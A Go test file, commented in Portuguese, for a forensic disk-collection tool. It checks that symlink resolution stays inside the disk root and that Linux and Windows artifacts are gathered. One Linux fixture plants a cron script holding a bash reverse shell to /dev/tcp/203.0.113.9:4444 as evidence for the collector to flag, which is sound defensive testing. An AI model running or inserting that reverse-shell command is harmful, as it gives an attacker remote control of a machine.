package collector

import (
	"bytes"
	"context"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"

	"github.com/DanielDz21/pentefino-forense/internal/evidence"
)

type logMudo struct{}

func (logMudo) Printf(string, ...any) {}

func arvore(t *testing.T, arquivos map[string]string) string {
	t.Helper()
	raiz := t.TempDir()
	for rel, conteudo := range arquivos {
		p := filepath.Join(raiz, filepath.FromSlash(rel))
		os.MkdirAll(filepath.Dir(p), 0o755)
		if err := os.WriteFile(p, []byte(conteudo), 0o755); err != nil {
			t.Fatal(err)
		}
	}
	return raiz
}

// Um link absoluto dentro do disco aponta para dentro do disco, nunca para a
// máquina do analista; ".." não sobe além da raiz.
func TestResolverNaRaizNaoSaiDoDisco(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("links simbólicos exigem privilégio no Windows")
	}
	fora := t.TempDir()
	os.WriteFile(filepath.Join(fora, "segredo"), []byte("da máquina do analista"), 0o644)
	raiz := arvore(t, map[string]string{"usr/bin/ls": "x", "run/resolv.conf": "do disco", "etc/passwd": "root:x:0:0::/root:/bin/sh\n"})
	os.Symlink("/run/resolv.conf", filepath.Join(raiz, "etc/resolv.conf")) // absoluto
	os.Symlink("usr/bin", filepath.Join(raiz, "bin"))                      // relativo
	os.Symlink(filepath.Join(fora, "segredo"), filepath.Join(raiz, "etc/fora"))
	os.Symlink("../../../../../../"+strings.TrimPrefix(fora, "/")+"/segredo", filepath.Join(raiz, "etc/sobe"))
	os.Symlink("laco", filepath.Join(raiz, "etc/laco"))

	casos := map[string]string{
		"etc/resolv.conf":  filepath.Join(raiz, "run/resolv.conf"),
		"bin/ls":           filepath.Join(raiz, "usr/bin/ls"),
		"../../etc/passwd": filepath.Join(raiz, "etc/passwd"),
	}
	for rel, quer := range casos {
		if tem, err := resolverNaRaiz(raiz, rel); err != nil || tem != quer {
			t.Errorf("%s => %q %v, esperado %q", rel, tem, err, quer)
		}
	}
	for _, rel := range []string{"etc/fora", "etc/sobe"} {
		tem, err := resolverNaRaiz(raiz, rel)
		if err != nil || !strings.HasPrefix(tem, raiz+string(filepath.Separator)) {
			t.Errorf("%s saiu do disco: %q %v", rel, tem, err)
		}
		if b, _ := os.ReadFile(tem); strings.Contains(string(b), "analista") {
			t.Errorf("%s leu arquivo da máquina do analista", rel)
		}
	}
	if _, err := resolverNaRaiz(raiz, "etc/laco"); err == nil {
		t.Error("laço de links deveria dar erro")
	}
}

func TestColetaDeDiscoLinux(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("usa links simbólicos e permissões do Linux")
	}
	raiz := arvore(t, map[string]string{
		"etc/passwd":                "root:x:0:0::/root:/bin/sh\nana:x:1000:1000::/home/ana:/bin/sh\n",
		"etc/hostname":              "srv-web01\n",
		"etc/cron.d/lab":            "*/5 * * * * root /usr/local/bin/atualiza.sh\n",
		"usr/local/bin/atualiza.sh": "#!/bin/sh\nbash -i >& /dev/tcp/203.0.113.9/4444 0>&1\n",
		"tmp/.x/payload":            "#!/bin/sh\n",
	})
	os.Symlink("/usr/local/bin/atualiza.sh", filepath.Join(raiz, "usr/local/bin/link.sh"))
	arts, _, err := Carregar("linux", "")
	if err != nil {
		t.Fatal(err)
	}
	saida := t.TempDir()
	m := &evidence.Manifest{}
	r := &Runner{Dir: saida, Manifest: m, Log: logMudo{}, Env: Env{OS: "linux", Raiz: raiz, Profile: Completo, Privileged: true, MaxFileSize: 1 << 30, OutDir: saida}}
	r.Run(context.Background(), arts)

	por := map[string][]evidence.Entry{}
	for _, e := range m.Entries {
		por[e.ArtifactID] = append(por[e.ArtifactID], e)
	}
	// arquivo copiado com o caminho de origem, sem a raiz
	if b, err := os.ReadFile(filepath.Join(saida, "arquivos/etc/cron.d/lab")); err != nil || !strings.Contains(string(b), "atualiza.sh") {
		t.Errorf("cron não copiado para o caminho de sempre: %v", err)
	}
	// o que depende da máquina ligada fica ignorado, com o motivo
	for _, id := range []string{"processos.proc", "rede.conexoes_proc", "sistema.host", "persistencia.systemd_units"} {
		es := por[id]
		if len(es) != 1 || es[0].Status != evidence.StatusIgnorado || !strings.Contains(es[0].Error, "disco montado") {
			t.Errorf("%s: %+v", id, es)
		}
	}
	// nativos de arquivo rodam dentro do disco e registram o caminho de origem
	tmp, _ := os.ReadFile(filepath.Join(saida, "arquivos/temporarios.csv"))
	if !bytes.Contains(tmp, []byte("\n/tmp/.x/payload,")) || bytes.Contains(tmp, []byte(raiz)) {
		t.Errorf("temporarios.csv: %s", tmp)
	}
	alvos, _ := os.ReadFile(filepath.Join(saida, "persistencia/cron_alvos.jsonl"))
	if !bytes.Contains(alvos, []byte(`"caminho":"/usr/local/bin/atualiza.sh"`)) || !bytes.Contains(alvos, []byte("/dev/tcp/")) ||
		!bytes.Contains(alvos, []byte(`"citado_em":["/etc/cron.d/lab"]`)) || bytes.Contains(alvos, []byte(raiz)) {
		t.Errorf("cron_alvos.jsonl: %s", alvos)
	}
	if HostDoDisco(raiz) != "srv-web01" {
		t.Errorf("host: %q", HostDoDisco(raiz))
	}
	if so, err := DetectarSistemaDoDisco(raiz); so != "linux" || err != nil {
		t.Errorf("sistema: %q %v", so, err)
	}
}

// Disco de Windows lido num sistema que diferencia maiúsculas: variáveis,
// barras e caixa são do disco, e o que o wevtutil exportaria é um arquivo.
func TestColetaDeDiscoWindows(t *testing.T) {
	raiz := arvore(t, map[string]string{
		"WINDOWS/system32/config/SYSTEM":                                          "regf",
		"WINDOWS/system32/winevt/Logs/Security.evtx":                              "ElfFile",
		"WINDOWS/system32/winevt/Logs/Microsoft-Windows-Sysmon%4Operational.evtx": "ElfFile",
		"WINDOWS/Prefetch/CMD.EXE-AAAAAAAA.pf":                                    "MAM",
		"WINDOWS/system32/drivers/etc/hosts":                                      "127.0.0.1 localhost\n",
		"Users/ana/NTUSER.DAT":                                                    "regf",
		"Users/ana/AppData/Roaming/Microsoft/Windows/Recent/doc.lnk":              "L",
	})
	if so, err := DetectarSistemaDoDisco(raiz); so != "windows" || err != nil {
		t.Fatalf("sistema: %q %v", so, err)
	}
	arts, _, err := Carregar("windows", "")
	if err != nil {
		t.Fatal(err)
	}
	saida := t.TempDir()
	m := &evidence.Manifest{}
	r := &Runner{Dir: saida, Manifest: m, Log: logMudo{}, Env: Env{OS: "windows", Raiz: raiz, Profile: Completo, Privileged: true, MaxFileSize: 1 << 30, OutDir: saida}}
	r.Run(context.Background(), arts)

	for _, rel := range []string{
		"logs/evtx/Security.evtx",
		"registro/SYSTEM",
		"logs/evtx/Microsoft-Windows-Sysmon_Operational.evtx",
		"arquivos/C/WINDOWS/Prefetch/CMD.EXE-AAAAAAAA.pf",
		"arquivos/C/WINDOWS/system32/drivers/etc/hosts",
		"arquivos/C/Users/ana/AppData/Roaming/Microsoft/Windows/Recent/doc.lnk",
	} {
		if _, err := os.Stat(filepath.Join(saida, filepath.FromSlash(rel))); err != nil {
			t.Errorf("faltou %s", rel)
		}
	}
	var copiados, ignorados int
	origemComLetra := false
	for _, e := range m.Entries {
		switch e.Status {
		case evidence.StatusOK:
			copiados++
			origemComLetra = origemComLetra || strings.HasPrefix(e.Source, `C:\`)
		case evidence.StatusIgnorado:
			ignorados++
		}
		if strings.Contains(e.File, "NTUSER") || strings.Contains(e.File, "SYSTEM") {
			t.Logf("registro copiado em %s (origem %s)", e.File, e.Source)
		}
	}
	if copiados < 5 || ignorados == 0 || !origemComLetra {
		t.Errorf("%d copiados, %d ignorados, origem com letra de unidade: %v", copiados, ignorados, origemComLetra)
	}
}
